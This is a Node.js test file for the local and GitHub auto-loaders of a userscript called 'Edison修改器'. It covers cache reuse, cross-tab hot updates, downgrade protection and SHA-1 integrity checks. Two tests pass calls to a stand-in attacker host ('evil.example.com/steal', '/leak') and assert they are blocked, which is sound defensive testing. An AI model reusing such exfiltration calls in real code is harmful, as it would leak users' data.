'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const crypto = require('node:crypto');

const ROOT = __dirname;
const LOCAL_LOADER_PATH = path.join(ROOT, 'Edison修改器-本機自動載入殼.user.js');
const GH_LOADER_PATH = path.join(ROOT, 'Edison修改器-GitHub自動載入殼.user.js');
const LATEST_SCRIPT_PATH = path.join(ROOT, 'Edison修改器-latest.user.js');
const SERVER_PATH = path.join(ROOT, 'edison-local-sync', 'server.js');

const localLoaderSrc = fs.readFileSync(LOCAL_LOADER_PATH, 'utf8');
const ghLoaderSrc = fs.readFileSync(GH_LOADER_PATH, 'utf8');

function sha1Hex(str) {
  return crypto.createHash('sha1').update(str, 'utf8').digest('hex');
}

function gitBlobSha1Hex(str) {
  const body = Buffer.from(str, 'utf8');
  const header = Buffer.from('blob ' + body.length + '\0', 'utf8');
  return crypto.createHash('sha1').update(Buffer.concat([header, body])).digest('hex');
}

function makeSampleUserscript(ver, extraBody = '') {
  const pad = '// ' + 'x'.repeat(52000) + '\n';
  return (
    `const EDISON_VERSION = '${ver}';\n` +
    `const EDISON_CORE_ABI = 'core-abi-v1';\n` +
    `unsafeWindow.__TEST_BOOTED = (unsafeWindow.__TEST_BOOTED || 0) + 1;\n` +
    `unsafeWindow.__TEST_LAST_VER = EDISON_VERSION;\n` +
    `unsafeWindow.__TEST_GM_API = { GM_getValue, GM_setValue, GM_deleteValue, GM_addValueChangeListener, GM_xmlhttpRequest, __EDISON_LOCAL_SYNC_CFG };\n` +
    extraBody + '\n' +
    pad
  );
}

function createLoaderHarness(loaderSrc, opts = {}) {
  const gmStore = new Map(Object.entries(opts.initialGm || {}));
  const gmListeners = new Map();
  const menuCommands = [];
  const xhrCalls = [];
  const timers = [];
  let reloaded = 0;

  const pageListeners = new Map();
  const pageWin = {
    addEventListener(type, fn) {
      if (!pageListeners.has(type)) pageListeners.set(type, new Set());
      pageListeners.get(type).add(fn);
    },
    removeEventListener(type, fn) {
      pageListeners.get(type)?.delete(fn);
    },
    dispatchEvent(ev) {
      const set = pageListeners.get(ev.type);
      if (set) {
        for (const fn of [...set]) fn(ev);
      }
      return true;
    },
    location: { reload() { reloaded++; } }
  };

  class FakeCustomEvent {
    constructor(type, init) {
      this.type = type;
      this.detail = init?.detail;
    }
  }

  let moCallback = null;
  class FakeMutationObserver {
    constructor(cb) { this._cb = cb; this._connected = false; }
    observe() { this._connected = true; moCallback = this._cb; }
    disconnect() { this._connected = false; if (moCallback === this._cb) moCallback = null; }
  }

  const makeEl = (tag) => ({
    tagName: String(tag || 'DIV').toUpperCase(),
    style: { cssText: '' },
    children: [],
    isConnected: true,
    textContent: '',
    innerHTML: '',
    addEventListener() {},
    removeEventListener() {},
    appendChild(child) {
      this.children.push(child);
      if (child.tagName === 'SCRIPT' && typeof child.textContent === 'string') {
        vm.runInContext(child.textContent, sandbox);
      }
      return child;
    },
    replaceChildren(...nodes) { this.children = nodes; },
    remove() { this.isConnected = false; },
    querySelector() { return null; }
  });

  const docEl = opts.delayDocEl ? null : makeEl('HTML');
  const doc = {
    documentElement: docEl,
    head: null,
    body: null,
    hidden: false,
    readyState: opts.readyState || 'loading',
    addEventListener() {},
    removeEventListener() {},
    querySelector() { return null; },
    createElement(tag) { return makeEl(tag); }
  };

  const gmSetValue = (k, v, remote = false) => {
    const prev = gmStore.get(k);
    gmStore.set(k, v);
    const cbs = gmListeners.get(k);
    if (cbs) for (const cb of cbs) cb(k, prev, v, remote);
  };
  const gmGetValue = (k, d) => (gmStore.has(k) ? gmStore.get(k) : d);
  const gmDeleteValue = (k) => { gmStore.delete(k); };
  const gmAddValueChangeListener = (k, cb) => {
    if (!gmListeners.has(k)) gmListeners.set(k, new Set());
    gmListeners.get(k).add(cb);
    return 1;
  };

  const gmXmlhttpRequest = (details) => {
    xhrCalls.push({ url: details.url, headers: details.headers || {}, method: details.method || 'GET' });
    const handler = opts.onXhr || (() => ({ status: 500, responseText: '' }));
    Promise.resolve().then(async () => {
      try {
        const res = await handler(details);
        if (res && res.networkError) {
          details.onerror?.(new Error(res.networkError));
        } else {
          details.onload?.(res);
        }
      } catch (e) {
        details.onerror?.(e);
      }
    });
    return { abort() {} };
  };

  const ssMap = new Map();
  const sandbox = {
    window: pageWin,
    unsafeWindow: pageWin,
    document: doc,
    location: pageWin.location,
    CustomEvent: FakeCustomEvent,
    MutationObserver: FakeMutationObserver,
    URL,
    TextEncoder,
    Uint8Array,
    crypto: globalThis.crypto,
    console: { log() {}, warn() {}, error() {} },
    sessionStorage: {
      getItem: (k) => (ssMap.has(k) ? ssMap.get(k) : null),
      setItem: (k, v) => ssMap.set(k, String(v)),
      removeItem: (k) => ssMap.delete(k)
    },
    setTimeout: (fn, ms) => {
      const id = setTimeout(fn, Math.min(Number(ms) || 0, 50));
      timers.push(id);
      return id;
    },
    clearTimeout: (id) => clearTimeout(id),
    setInterval: () => 0,
    clearInterval: () => {},
    GM_getValue: gmGetValue,
    GM_setValue: gmSetValue,
    GM_deleteValue: gmDeleteValue,
    GM_addValueChangeListener: gmAddValueChangeListener,
    GM_xmlhttpRequest: gmXmlhttpRequest,
    GM_registerMenuCommand: (title, fn) => menuCommands.push({ title, fn })
  };

  vm.createContext(sandbox);
  vm.runInContext(loaderSrc, sandbox);

  const flush = () => new Promise((r) => setTimeout(r, 80));
  const mountDocEl = () => {
    doc.documentElement = makeEl('HTML');
    if (moCallback) moCallback([], { disconnect() { moCallback = null; } });
  };
  const cleanup = () => { for (const id of timers) clearTimeout(id); };

  return {
    pageWin,
    doc,
    gmStore,
    emitRemoteGm: (k, v) => gmSetValue(k, v, true),
    menuCommands,
    xhrCalls,
    getReloaded: () => reloaded,
    mountDocEl,
    flush,
    cleanup,
    api: () => pageWin[Symbol.for('edison.loader.api.v1')]
  };
}

test('loader headers include @noframes, @run-at document-start, GM_registerMenuCommand, and synced version', () => {
  for (const [name, src] of [['local', localLoaderSrc], ['github', ghLoaderSrc]]) {
    assert.match(src, /@noframes/, `${name} loader should declare @noframes`);
    assert.match(src, /@run-at\s+document-start/, `${name} loader should run at document-start`);
    assert.match(src, /@grant\s+GM_registerMenuCommand/, `${name} loader should grant GM_registerMenuCommand`);
    assert.match(src, /@sandbox\s+JavaScript/, `${name} loader should declare @sandbox JavaScript`);
    assert.match(src, /@version\s+7\.2\.12-/, `${name} loader version should be updated to 7.2.12-*`);
  }
});

test('local loader: delayed documentElement warm-boots via MutationObserver without missed boot', async () => {
  const code = makeSampleUserscript('7.2.12-gemini');
  const sha = sha1Hex(code);
  const h = createLoaderHarness(localLoaderSrc, {
    delayDocEl: true,
    initialGm: {
      __edison_loader_code_v2: code,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.12-gemini', sha1: sha, size: code.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.12-gemini', sha1: sha, coreAbi: 'core-abi-v1' }) };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    assert.equal(h.pageWin.__TEST_BOOTED, undefined);
    h.mountDocEl();
    assert.equal(h.pageWin.__TEST_BOOTED, 1);
    assert.equal(h.pageWin.__TEST_LAST_VER, '7.2.12-gemini');
    await h.flush();
    assert.equal(h.xhrCalls.filter((x) => x.url.includes('/script/latest.js')).length, 0);
  } finally {
    h.cleanup();
  }
});

test('local loader: multi-tab GM cache reuse avoids redundant 4.9MB HTTP download in fetchLatest', async () => {
  const v1 = makeSampleUserscript('7.2.11-gemini');
  const v2 = makeSampleUserscript('7.2.12-gemini');
  const sha1V1 = sha1Hex(v1);
  const sha1V2 = sha1Hex(v2);

  const h = createLoaderHarness(localLoaderSrc, {
    initialGm: {
      __edison_loader_code_v2: v1,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.11-gemini', sha1: sha1V1, size: v1.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.12-gemini', sha1: sha1V2, coreAbi: 'core-abi-v1' }) };
      }
      return { status: 200, responseText: v2 };
    }
  });
  try {
    await h.flush();
    // Simulate another tab having written v2 into GM cache; reset XHR counter and call fetchLatest
    h.gmStore.set('__edison_loader_code_v2', v2);
    h.gmStore.set('__edison_loader_meta_v2', JSON.stringify({ version: '7.2.12-gemini', sha1: sha1V2, size: v2.length }));
    const beforeLatestHits = h.xhrCalls.filter((x) => x.url.includes('/script/latest.js')).length;

    const fetched = await h.api().fetchLatest({ force: true });
    assert.equal(fetched.ok, true);
    assert.equal(fetched.meta.sha1, sha1V2);
    assert.equal(fetched.meta.version, '7.2.12-gemini');
    const afterLatestHits = h.xhrCalls.filter((x) => x.url.includes('/script/latest.js')).length;
    assert.equal(afterLatestHits, beforeLatestHits, 'fetchLatest should reuse verified GM cache without re-downloading /script/latest.js');
    assert.equal(h.menuCommands.length, 6);
  } finally {
    h.cleanup();
  }
});

test('local loader: cross-tab GM update propagates to running tab with 0 HTTP traffic and auto hot-updates', async () => {
  const v1 = makeSampleUserscript('7.2.11-gemini');
  const v2 = makeSampleUserscript('7.2.12-gemini');
  const sha1 = sha1Hex(v1);
  const sha2 = sha1Hex(v2);
  const hotCalls = [];

  const h = createLoaderHarness(localLoaderSrc, {
    initialGm: {
      __edison_loader_code_v2: v1,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.11-gemini', sha1, coreAbi: 'core-abi-v1', size: v1.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.11-gemini', sha1, coreAbi: 'core-abi-v1' }) };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    await h.flush();
    // Simulate in-world runtime with hotUpdate support
    h.pageWin[Symbol.for('__w_rt_state_v1')] = { G: { inWorld: true, inPk: false } };
    h.pageWin[Symbol.for('__w_rt_core_args_v1')] = { coreAbi: 'core-abi-v1', args: [] };
    h.pageWin[Symbol.for('__w_rt_active_runtime_v1')] = {
      hotUpdate: async (opts) => { hotCalls.push(opts); return { ok: true, swapped: true }; }
    };
    const xhrBefore = h.xhrCalls.length;

    // Another tab writes v2 into GM storage -> fires remote GM_addValueChangeListener
    h.gmStore.set('__edison_loader_code_v2', v2);
    h.emitRemoteGm('__edison_loader_meta_v2', JSON.stringify({ version: '7.2.12-gemini', sha1: sha2, coreAbi: 'core-abi-v1', size: v2.length }));
    await new Promise((r) => setTimeout(r, 120));

    assert.equal(hotCalls.length, 1, 'running tab should auto hot-update from cross-tab GM cache');
    assert.equal(hotCalls[0].via, 'local-loader-cross-tab');
    assert.equal(h.xhrCalls.length, xhrBefore, 'cross-tab propagation must require 0 HTTP requests');
    assert.equal(h.api().info().runningSha1, sha2);
    assert.equal(h.api().info().runningVersion, '7.2.12-gemini');
  } finally {
    h.cleanup();
  }
});

test('local loader: defers auto hot-update while actively in PK and blocks silent downgrade', async () => {
  const vNew = makeSampleUserscript('7.2.12-gemini');
  const vOld = makeSampleUserscript('7.2.3-gemini');
  const shaNew = sha1Hex(vNew);
  const shaOld = sha1Hex(vOld);

  // 1) Downgrade guard: running 7.2.12 must not silently downgrade to 7.2.3
  const hDown = createLoaderHarness(localLoaderSrc, {
    initialGm: {
      __edison_loader_code_v2: vNew,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.12-gemini', sha1: shaNew, coreAbi: 'core-abi-v1', size: vNew.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.3-gemini', sha1: shaOld, coreAbi: 'core-abi-v1' }) };
      }
      return { status: 200, responseText: vOld };
    }
  });
  try {
    await hDown.flush();
    assert.equal(hDown.getReloaded(), 0, 'must NOT reload to downgrade newer running version');
    assert.equal(hDown.api().info().runningVersion, '7.2.12-gemini');
  } finally {
    hDown.cleanup();
  }

  // 2) PK deferral: when G.inPk is true, hotUpdate must NOT fire immediately
  const v1 = makeSampleUserscript('7.2.11-gemini');
  const sha1 = sha1Hex(v1);
  const hotCalls = [];
  const hPk = createLoaderHarness(localLoaderSrc, {
    initialGm: {
      __edison_loader_code_v2: v1,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.11-gemini', sha1, coreAbi: 'core-abi-v1', size: v1.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.11-gemini', sha1, coreAbi: 'core-abi-v1' }) };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    await hPk.flush();
    hPk.pageWin[Symbol.for('__w_rt_state_v1')] = { G: { inWorld: true, inPk: true } };
    hPk.pageWin[Symbol.for('__w_rt_core_args_v1')] = { coreAbi: 'core-abi-v1', args: [] };
    hPk.pageWin[Symbol.for('__w_rt_active_runtime_v1')] = {
      hotUpdate: async (opts) => { hotCalls.push(opts); return { ok: true, swapped: true }; }
    };
    hPk.gmStore.set('__edison_loader_code_v2', vNew);
    hPk.emitRemoteGm('__edison_loader_meta_v2', JSON.stringify({ version: '7.2.12-gemini', sha1: shaNew, coreAbi: 'core-abi-v1', size: vNew.length }));
    await new Promise((r) => setTimeout(r, 80));
    assert.equal(hotCalls.length, 0, 'must defer auto hot-update while actively in PK');
  } finally {
    hPk.cleanup();
  }
});

test('GitHub loader: raw fallback detects same-version same-size hotfix via SHA-1 and blocks dual-source downgrade', async () => {
  const vA = makeSampleUserscript('7.2.12-gemini', '// hotfix A1');
  const vB = makeSampleUserscript('7.2.12-gemini', '// hotfix B2');
  assert.equal(vA.length, vB.length, 'must have identical byte length to test SHA-1 detection');
  const shaA = sha1Hex(vA);
  const shaB = sha1Hex(vB);
  assert.notEqual(shaA, shaB);

  const hotCalls = [];
  const h = createLoaderHarness(ghLoaderSrc, {
    initialGm: {
      __edison_gh_loader_cfg_v1: JSON.stringify({ mode: 'github-only', syncProfiles: false }),
      __edison_gh_loader_code_v1: vA,
      __edison_gh_loader_meta_v1: JSON.stringify({ source: 'github-raw', version: '7.2.12-gemini', sha: 'raw:' + shaA, contentSha1: shaA, coreAbi: 'core-abi-v1', size: vA.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/git/trees/')) return { status: 403, responseText: 'rate limited' };
      if (d.url.includes('raw.githubusercontent.com')) return { status: 200, responseText: vB };
      return { status: 404, responseText: '' };
    }
  });
  try {
    h.pageWin[Symbol.for('__w_rt_state_v1')] = { G: { inWorld: true, inPk: false } };
    h.pageWin[Symbol.for('__w_rt_core_args_v1')] = { coreAbi: 'core-abi-v1', args: [] };
    h.pageWin[Symbol.for('__w_rt_active_runtime_v1')] = {
      hotUpdate: async (opts) => { hotCalls.push(opts); return { ok: true, swapped: true }; }
    };
    await h.flush();
    assert.equal(hotCalls.length, 1, 'raw fallback MUST detect same-version same-size hotfix via content SHA-1 and auto hot-update');
    assert.equal(h.api().info().runningSha1, shaB);
  } finally {
    h.cleanup();
  }

  // Dual-source downgrade protection: running local 7.2.12 must not downgrade to older GitHub 7.2.3
  const vOld = makeSampleUserscript('7.2.3-gemini');
  const blobOld = gitBlobSha1Hex(vOld);
  const hNoDown = createLoaderHarness(ghLoaderSrc, {
    initialGm: {
      __edison_gh_loader_cfg_v1: JSON.stringify({ mode: 'github-only', syncProfiles: false }),
      __edison_gh_loader_code_v1: vB,
      __edison_gh_loader_meta_v1: JSON.stringify({ source: 'local', version: '7.2.12-gemini', sha: 'local:' + shaB, contentSha1: shaB, coreAbi: 'core-abi-v1', size: vB.length })
    },
    onXhr: (d) => {
      if (d.url.includes('/git/trees/')) {
        return { status: 200, responseText: JSON.stringify({ sha: 'commit123', tree: [{ type: 'blob', path: 'Edison修改器-latest.user.js', sha: blobOld }] }) };
      }
      if (d.url.includes('/git/blobs/' + blobOld)) return { status: 200, responseText: vOld };
      return { status: 404, responseText: '' };
    }
  });
  try {
    await hNoDown.flush();
    assert.equal(hNoDown.getReloaded(), 0, 'GitHub loader must NOT downgrade newer local 7.2.12 to older GitHub 7.2.3');
    assert.equal(hNoDown.api().info().runningVersion, '7.2.12-gemini');
  } finally {
    hNoDown.cleanup();
  }
});

test('local loader: auto-falls back from 127.0.0.1 to localhost and supports GitHub backup boot', async () => {
  const code = makeSampleUserscript('7.2.12-gemini');
  const sha = sha1Hex(code);
  const h = createLoaderHarness(localLoaderSrc, {
    onXhr: (d) => {
      if (d.url.startsWith('http://127.0.0.1:38945')) {
        return { networkError: 'ERR_CONNECTION_REFUSED' };
      }
      if (d.url.startsWith('http://localhost:38945/script/meta')) {
        return { status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.12-gemini', sha1: sha, coreAbi: 'core-abi-v1' }) };
      }
      if (d.url.startsWith('http://localhost:38945/script/latest.js')) {
        return { status: 200, responseText: code };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    await h.flush();
    assert.equal(h.pageWin.__TEST_BOOTED, 1, 'should boot via localhost fallback when 127.0.0.1 fails');
    assert.equal(h.api().info().baseUrl, 'http://localhost:38945');
  } finally {
    h.cleanup();
  }

  // Also test GitHub raw fallback when both loopback hosts fail
  const h2 = createLoaderHarness(localLoaderSrc, {
    onXhr: (d) => {
      if (d.url.startsWith('https://raw.githubusercontent.com/')) {
        return { status: 200, responseText: code };
      }
      return { networkError: 'ERR_CONNECTION_REFUSED' };
    }
  });
  try {
    await h2.flush();
    assert.equal(h2.pageWin.__TEST_BOOTED, undefined);
    const ghRes = await h2.api().fetchGithubBackup();
    assert.equal(ghRes.ok, true);
    assert.equal(ghRes.version, '7.2.12-gemini');
    assert.equal(h2.pageWin.__TEST_BOOTED, 1);
  } finally {
    h2.cleanup();
  }
});

test('local loader: runtime error preserves cache, private keys & non-local XHR are blocked', async () => {
  const code = makeSampleUserscript('7.2.12-gemini', 'throw new Error("simulated runtime boom");');
  const sha = sha1Hex(code);
  const h = createLoaderHarness(localLoaderSrc, {
    initialGm: {
      __edison_loader_code_v2: code,
      __edison_loader_meta_v2: JSON.stringify({ version: '7.2.12-gemini', sha1: sha, size: code.length })
    },
    onXhr: () => ({ status: 200, responseText: JSON.stringify({ ok: true, version: '7.2.12-gemini', sha1: sha }) })
  });
  try {
    await h.flush();
    assert.equal(h.gmStore.get('__edison_loader_code_v2'), code, 'runtime error must NOT wipe cached code');
    const gmApi = h.pageWin.__TEST_GM_API;
    assert.equal(gmApi.GM_getValue('__edison_loader_code_v2', 'DENIED'), 'DENIED');
    let blockedErr = null;
    gmApi.GM_xmlhttpRequest({ url: 'https://evil.example.com/steal', onerror: (e) => { blockedErr = e; } });
    assert.ok(blockedErr && String(blockedErr.message).includes('BLOCKED_NON_LOCAL_XHR'));
  } finally {
    h.cleanup();
  }
});

test('GitHub loader: fetchLatest returns TRUE raw content SHA-1 (compatible with hotUpdate) and verifies Git blob SHA-1', async () => {
  const ghCode = makeSampleUserscript('7.2.12-gemini');
  const rawSha = sha1Hex(ghCode);
  const blobSha = gitBlobSha1Hex(ghCode);
  assert.notEqual(rawSha, blobSha);

  const h = createLoaderHarness(ghLoaderSrc, {
    initialGm: {
      __edison_gh_loader_cfg_v1: JSON.stringify({ mode: 'github-only', syncProfiles: false })
    },
    onXhr: (d) => {
      if (d.url.includes('/git/trees/')) {
        return {
          status: 200,
          responseHeaders: 'etag: "tree-v1"\r\n',
          responseText: JSON.stringify({
            tree: [{ type: 'blob', path: 'Edison修改器-latest.user.js', sha: blobSha }]
          })
        };
      }
      if (d.url.includes('/git/blobs/' + blobSha)) {
        return { status: 200, responseText: ghCode };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    await h.flush();
    const res = await h.api().fetchLatest({ force: true });
    assert.equal(res.ok, true);
    assert.equal(res.meta.sha1, rawSha, 'fetchLatest meta.sha1 MUST be raw content SHA-1, not Git blob SHA');
    assert.equal(res.meta.contentSha1, rawSha);
    assert.equal(res.meta.sha, blobSha);
    assert.equal(res.meta.coreAbi, 'core-abi-v1');

    // Verify scopedXhr blocks external URLs in GitHub loader too
    let blockedErr = null;
    h.pageWin.__TEST_GM_API.GM_xmlhttpRequest({ url: 'https://evil.example.com/leak', onerror: (e) => { blockedErr = e; } });
    assert.ok(blockedErr && String(blockedErr.message).includes('BLOCKED_NON_LOCAL_XHR'));
  } finally {
    h.cleanup();
  }
});

test('GitHub loader: rejects tampered GitHub blob SHA-1 mismatch and local content SHA-1 mismatch', async () => {
  const ghCode = makeSampleUserscript('7.2.12-gemini');
  const fakeBlobSha = '0'.repeat(40);
  const h = createLoaderHarness(ghLoaderSrc, {
    initialGm: {
      __edison_gh_loader_cfg_v1: JSON.stringify({ mode: 'github-only', syncProfiles: false })
    },
    onXhr: (d) => {
      if (d.url.includes('/git/trees/')) {
        return {
          status: 200,
          responseText: JSON.stringify({
            tree: [{ type: 'blob', path: 'Edison修改器-latest.user.js', sha: fakeBlobSha }]
          })
        };
      }
      if (d.url.includes('/git/blobs/')) {
        return { status: 200, responseText: ghCode };
      }
      return { status: 404, responseText: '' };
    }
  });
  try {
    await h.flush();
    await assert.rejects(() => h.api().fetchLatest({ forceRedownload: true }), /Blob SHA-1 校驗不符/);
  } finally {
    h.cleanup();
  }
});

test('Edison修改器-latest.user.js hotUpdate regexes & server.js loader delivery headers are clean', () => {
  const latestSrc = fs.readFileSync(LATEST_SCRIPT_PATH, 'utf8');
  assert.doesNotMatch(latestSrc, /EDISON_VERSIONs\*=/, 'dropped backslash regex typo must stay fixed');
  assert.doesNotMatch(latestSrc, /EDISON_CORE_ABIs\*=/, 'dropped backslash regex typo must stay fixed');
  assert.match(latestSrc, /EDISON_VERSION\\s\*=\\s\*\['"\]\(\[\^'"\]\+\)\['"\]/);
  assert.match(latestSrc, /EDISON_CORE_ABI\\s\*=\\s\*\['"\]\(\[\^'"\]\+\)\['"\]/);

  const srvSrc = fs.readFileSync(SERVER_PATH, 'utf8');
  assert.match(srvSrc, /'X-Edison-Loader-Version':\s*lSnap\.version/);
  assert.match(srvSrc, /if-none-match[\s\S]{0,120}lSnap\.etag[\s\S]{0,80}304/);
});
